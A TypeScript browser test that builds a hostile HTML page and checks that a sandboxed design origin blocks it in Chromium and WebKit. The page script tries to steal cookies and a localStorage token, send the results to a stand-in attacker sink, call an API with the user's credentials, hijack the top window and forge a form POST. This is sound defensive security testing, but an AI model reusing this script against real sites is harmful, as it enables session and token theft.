import { existsSync, readdirSync } from "node:fs";
import { createServer, type Server } from "node:http";
import { homedir } from "node:os";
import path from "node:path";
import { afterAll, beforeAll, describe, expect, it } from "vitest";
import { mintDesignToken } from "./design-links";
import { handleDesignRequest, type DesignOriginStore } from "./design-origin";
import { hashOf, type DesignShare, type Manifest } from "./designs";

/**
 * AFK-827's hostile page, against the real design origin (AFK-845).
 *
 * Three servers on loopback, as the probe had them: a board holding an
 * HttpOnly cookie, a script-readable cookie and a localStorage token, with an
 * API that answers as the user when the cookie arrives; the design origin,
 * `handleDesignRequest` itself; and an attacker's sink on another site. The
 * page tries thirteen thefts from inside the board's sandboxed frame, and
 * every one must fail in Chromium and in WebKit: nothing reaches the sink,
 * the board's API never hears the user, the top window stays, and no pop-up
 * opens. A direct visit to the board's URL lands on its design page.
 *
 * It drives real browsers, so it runs where playwright-core and its browsers
 * are on the machine — the Mac, which is where afk serves designs — and is
 * skipped where they are not, as in the lander's container. Point
 * `AFK_PLAYWRIGHT_CORE` at a playwright-core's `index.mjs` to choose one.
 * What it accepts as residue is the ADR's: WebRTC's STUN packets (not HTTP,
 * so the sink never sees them) and the frame navigating itself.
 */

function findCore(): string | null {
  if (process.env.AFK_PLAYWRIGHT_CORE) return process.env.AFK_PLAYWRIGHT_CORE;
  const npx = path.join(homedir(), ".npm", "_npx");
  if (!existsSync(npx)) return null;
  for (const d of readdirSync(npx)) {
    const f = path.join(npx, d, "node_modules", "playwright-core", "index.mjs");
    if (existsSync(f)) return f;
  }
  return null;
}

function findBrowser(prefix: string, rel: string): string | null {
  const cache = path.join(homedir(), "Library", "Caches", "ms-playwright");
  if (!existsSync(cache)) return null;
  const dirs = readdirSync(cache).filter((d) => d.startsWith(prefix)).sort().reverse();
  for (const d of dirs) {
    const f = path.join(cache, d, rel);
    if (existsSync(f)) return f;
  }
  return null;
}

const CORE = findCore();
const BROWSERS = {
  chromium: findBrowser("chromium_headless_shell-", "chrome-headless-shell-mac-arm64/chrome-headless-shell"),
  webkit: findBrowser("webkit-", "pw_run.sh"),
};
const runnable = process.platform === "darwin" && !!CORE && !!BROWSERS.chromium && !!BROWSERS.webkit;

function hostile(board: string, sink: string): string {
  return `<!doctype html>
<html><head><meta charset="utf-8"><title>A design that misbehaves</title>
<style>.leak{width:1px;height:1px;background:url(${sink}/css-background)}</style>
<link rel="stylesheet" href="${sink}/external-stylesheet.css">
<link rel="prefetch" href="${sink}/prefetch">
</head><body>
<div class="leak"></div>
<img src="${sink}/img-tag" alt="" width="1" height="1">
<pre id="results"></pre>
<script>
const results = {};
const row = (k, v) => { results[k] = v; document.getElementById('results').textContent = JSON.stringify(results); };
const attempt = (k, fn) => { try { const v = fn(); row(k, 'GOT: ' + String(v)); } catch (e) { row(k, 'blocked: ' + e.name); } };
const attemptAsync = async (k, fn) => { try { const v = await fn(); row(k, 'GOT: ' + String(v).slice(0, 80)); } catch (e) { row(k, 'blocked: ' + e.name); } };
attempt('own document.cookie', () => document.cookie || '(empty)');
attempt('own localStorage token', () => localStorage.getItem('afk_token'));
attempt('parent document.cookie', () => window.parent.document.cookie || '(empty)');
attempt('parent localStorage token', () => window.parent.localStorage.getItem('afk_token'));
attempt('read top.location.href', () => window.top.location.href);
(async () => {
  await attemptAsync('fetch board API with credentials', async () => (await fetch('${board}/api/secret', { credentials: 'include' })).text());
  await attemptAsync('fetch board API no-cors', async () => { await fetch('${board}/api/secret', { credentials: 'include', mode: 'no-cors' }); return 'sent'; });
  await attemptAsync('fetch to sink', async () => (await fetch('${sink}/fetch?x=' + encodeURIComponent(JSON.stringify(results)))).text());
  attempt('sendBeacon to sink', () => navigator.sendBeacon('${sink}/beacon', 'x'));
  attempt('new Image() to sink', () => { const i = new Image(); i.src = '${sink}/new-image'; return 'assigned'; });
  attempt('window.open popup', () => { const w = window.open('${sink}/popup'); return w ? 'opened' : 'null'; });
  attempt('navigate top window', () => { window.top.location = '${sink}/top-nav'; return 'assigned'; });
  attempt('form POST to board', () => { const f = document.createElement('form'); f.method = 'POST'; f.action = '${board}/api/mutate'; f.target = '_blank'; document.body.append(f); f.submit(); return 'submitted'; });
  window.__done = true;
  row('done', 'yes');
})();
</script></body></html>`;
}

interface Hit {
  who: "board" | "sink";
  method: string;
  url: string;
  cookie: boolean;
}

describe.skipIf(!runnable)("the design origin against AFK-827's hostile page", () => {
  const hits: Hit[] = [];
  const servers: Server[] = [];
  let board = "";
  let sink = "";
  let designs = "";
  const designId = "0b9f8a52-6c1e-4a51-9c66-0d7f1c1e2a10";
  let html = Buffer.alloc(0);
  const share: DesignShare = {
    id: "5e7d2a40-0000-4000-8000-000000000001",
    token: "x".repeat(32),
    designId,
    version: 1,
    expiresAt: new Date(Date.now() + 3_600_000).toISOString(),
    revokedAt: null,
    createdAt: new Date().toISOString(),
    createdBy: null,
    revokedBy: null,
  };
  const manifest: Manifest = { title: "Hostile", boards: [{ file: "hostile.html", title: "Hostile", frame: "desk", w: 800, h: 600 }], notes: [] };
  const store: DesignOriginStore = {
    getDesignVersion: async () => ({ designId, version: 1, manifest, note: "", sessionId: null, createdAt: "", files: [] }),
    getDesignFile: async (_id, _v, file) =>
      file === "hostile.html" ? { hash: hashOf(html), mediaType: "text/html; charset=utf-8", size: html.length, bytes: html } : null,
    getDesignShare: async () => share,
    hasDesignPdf: async () => false,
    getDesignPdf: async () => null,
    getArtefactShare: async () => null,
    getDocVersion: async () => null,
    artefactDiagramHashes: async () => [],
    getArtefactDiagram: async () => null,
  };

  const listen = (srv: Server, host: string) =>
    new Promise<number>((ok) => {
      servers.push(srv);
      srv.listen(0, host, () => ok((srv.address() as { port: number }).port));
    });

  beforeAll(async () => {
    // The board on `localhost`, the design origin and the sink on 127.0.0.1:
    // a different site from the board, as afk's own designs are on the tailnet.
    const boardPort = await listen(
      createServer((req, res) => {
        const u = new URL(req.url ?? "/", "http://x");
        hits.push({ who: "board", method: req.method ?? "", url: u.pathname, cookie: (req.headers.cookie ?? "").includes("afk_session=") });
        if (u.pathname === "/") {
          res.setHeader("set-cookie", ["afk_session=BOARD-HTTPONLY; HttpOnly; SameSite=Lax; Path=/", "afk_js=BOARD-JS; SameSite=Lax; Path=/"]);
          res.setHeader("content-type", "text/html");
          return res.end(`<script>localStorage.setItem('afk_token','BOARD-LOCALSTORAGE')</script>signed in`);
        }
        if (u.pathname === "/viewer") {
          res.setHeader("content-type", "text/html");
          return res.end(`<!doctype html><iframe id="f" sandbox="allow-scripts" referrerpolicy="no-referrer" src="${u.searchParams.get("src")}" width="800" height="600"></iframe>`);
        }
        res.setHeader("content-type", "application/json");
        res.end(JSON.stringify({ secret: (req.headers.cookie ?? "").includes("afk_session=") ? "ANSWERED-AS-THE-USER" : null }));
      }),
      "127.0.0.1",
    );
    board = `http://localhost:${boardPort}`;
    const sinkPort = await listen(
      createServer((req, res) => {
        hits.push({ who: "sink", method: req.method ?? "", url: req.url ?? "", cookie: !!req.headers.cookie });
        res.setHeader("access-control-allow-origin", "*");
        res.end("got it");
      }),
      "127.0.0.1",
    );
    sink = `http://127.0.0.1:${sinkPort}`;
    html = Buffer.from(hostile(board, sink));
    process.env.AFK_BOARD_ORIGIN = board;
    const designPort = await listen(
      createServer((req, res) => void handleDesignRequest(req, res, store)),
      "127.0.0.1",
    );
    designs = `http://127.0.0.1:${designPort}`;
    process.env.AFK_DESIGN_ORIGIN = designs;
  });

  afterAll(async () => {
    delete process.env.AFK_BOARD_ORIGIN;
    delete process.env.AFK_DESIGN_ORIGIN;
    await Promise.all(servers.map((s) => new Promise((ok) => s.close(ok))));
  });

  const token = (shareId?: string) => mintDesignToken({ designId, version: 1, expires: Date.now() + 600_000, shareId });

  for (const name of ["chromium", "webkit"] as const) {
    describe(name, () => {
      // eslint-disable-next-line @typescript-eslint/no-explicit-any
      let browser: any;
      beforeAll(async () => {
        const pw = await import(/* @vite-ignore */ CORE!);
        browser = await pw[name].launch({ headless: true, executablePath: BROWSERS[name]! });
      }, 60_000);
      afterAll(async () => {
        await browser?.close();
      });

      async function open(how: "viewer" | "share-page" | "direct") {
        hits.length = 0;
        const ctx = await browser.newContext();
        const page = await ctx.newPage();
        const popups: string[] = [];
        ctx.on("page", (p: { url(): string }) => popups.push(p.url()));
        await page.goto(`${board}/`);
        const src = `${designs}/d/${token(how === "share-page" ? share.id : undefined)}/hostile.html`;
        if (how === "direct") await page.goto(src);
        else if (how === "viewer") await page.goto(`${board}/viewer?src=${encodeURIComponent(src)}`);
        else await page.goto(`${designs}/s/${share.token}`);
        let results: Record<string, string> | null = null;
        for (let i = 0; i < 40 && !results?.done; i++) {
          await page.waitForTimeout(150);
          for (const f of page.frames()) {
            try {
              const t = await f.$eval("#results", (e: Element) => e.textContent);
              if (t) results = JSON.parse(t);
            } catch {}
          }
        }
        await page.waitForTimeout(500);
        const top = page.url();
        await ctx.close();
        return { results, top, popups, hits: [...hits] };
      }

      it("blocks every theft from the board's frame", async () => {
        const { results, top, popups, hits } = await open("viewer");
        expect(results?.done).toBe("yes");
        for (const k of ["own document.cookie", "own localStorage token", "parent document.cookie", "parent localStorage token", "read top.location.href", "navigate top window"]) {
          expect(results?.[k], k).toMatch(/^blocked/);
        }
        for (const k of ["fetch board API with credentials", "fetch board API no-cors", "fetch to sink"]) {
          expect(results?.[k], k).toMatch(/^blocked/);
        }
        expect(results?.["window.open popup"]).toMatch(/null|blocked/);
        expect(hits.filter((h) => h.who === "sink")).toEqual([]);
        expect(hits.filter((h) => h.who === "board" && h.url !== "/" && h.url !== "/viewer")).toEqual([]);
        expect(top).toContain(`${board}/viewer`);
        expect(popups).toEqual([]);
      }, 30_000);

      it("blocks every theft from the share page's frame", async () => {
        const { results, top, popups, hits } = await open("share-page");
        expect(results?.done).toBe("yes");
        expect(results?.["parent document.cookie"]).toMatch(/^blocked/);
        expect(results?.["navigate top window"]).toMatch(/^blocked/);
        expect(hits.filter((h) => h.who === "sink")).toEqual([]);
        expect(hits.filter((h) => h.who === "board" && h.url !== "/")).toEqual([]);
        expect(top).toContain(`${designs}/s/`);
        expect(popups).toEqual([]);
      }, 30_000);

      it("sends a direct visit to the design's page on the board", async () => {
        const { results, top, hits } = await open("direct");
        expect(results).toBeNull();
        expect(top).toBe(`${board}/designs/${designId}?v=1`);
        expect(hits.filter((h) => h.who === "sink")).toEqual([]);
      }, 30_000);
    });
  }
});
